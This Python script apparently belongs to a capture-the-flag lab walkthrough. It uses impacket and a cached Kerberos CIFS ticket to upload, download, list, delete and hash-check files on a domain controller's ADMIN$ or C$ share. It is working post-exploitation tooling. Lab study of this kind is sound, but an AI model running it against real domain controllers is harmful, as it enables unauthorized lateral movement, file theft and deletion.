#!/usr/bin/env python3
# Fuente y referencia: RenatoCDM - https://github.com/RenatoCDM/guias-tryhackme-ptbr-publico/blob/d4f59f33b532da70f326b6af90a19226e2f4949d/series/advent-of-cyber/advent-of-cyber-2026-sidequest/side-quest-10-the-scaling-of-mt-ransummit.md?plain=1#L4
"""Transfer a file to/from the already-authorized SQ10 parent DC SMB share."""

import argparse
import hashlib
import os
from pathlib import Path

from impacket.smbconnection import SMBConnection


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("action", choices=("upload", "download", "stat", "delete"))
    parser.add_argument("remote", help="path relative to ADMIN$, using / separators")
    parser.add_argument("local", nargs="?", type=Path)
    parser.add_argument("--parent-ip", required=True)
    parser.add_argument("--parent-name", required=True)
    parser.add_argument("--username", required=True)
    parser.add_argument("--domain", required=True)
    parser.add_argument("--verify", action="store_true")
    parser.add_argument("--share", choices=("ADMIN$", "C$"), default="ADMIN$")
    args = parser.parse_args()
    if not os.environ.get("KRB5CCNAME"):
        parser.error("KRB5CCNAME must point to the parent CIFS ticket")
    if args.action in ("upload", "download") and args.local is None:
        parser.error("upload/download requires a local path")
    remote = args.remote.replace("/", "\\")
    conn = SMBConnection(args.parent_name, args.parent_ip, sess_port=445, timeout=30)
    conn.kerberosLogin(args.username, "", args.domain, useCache=True)
    try:
        if args.action == "upload":
            with args.local.open("rb") as fh:
                conn.putFile(args.share, remote, fh.read)
            print(f"Uploaded {args.local.name} to {args.share}\\{remote}")
        elif args.action == "download":
            fd = os.open(args.local, os.O_WRONLY | os.O_CREAT | os.O_TRUNC, 0o600)
            with os.fdopen(fd, "wb") as fh:
                conn.getFile(args.share, remote, fh.write)
            os.chmod(args.local, 0o600)
            print(f"Downloaded {args.share}\\{remote} to {args.local}")
        elif args.action == "delete":
            conn.deleteFile(args.share, remote)
            print(f"Deleted {args.share}\\{remote}")

        if args.action == "stat":
            entries = conn.listPath(args.share, remote)
            for entry in entries:
                print(f"{entry.get_longname()} {entry.get_filesize()} bytes")
        elif args.verify:
            digest = hashlib.sha256()
            conn.getFile(args.share, remote, digest.update)
            remote_hash = digest.hexdigest()
            print(f"Remote SHA256 {remote_hash}")
            if args.action == "upload":
                local_hash = hashlib.sha256(args.local.read_bytes()).hexdigest()
                print(f"Local  SHA256 {local_hash}")
                if remote_hash != local_hash:
                    raise SystemExit("Hash mismatch")
    finally:
        conn.logoff()


if __name__ == "__main__":
    main()
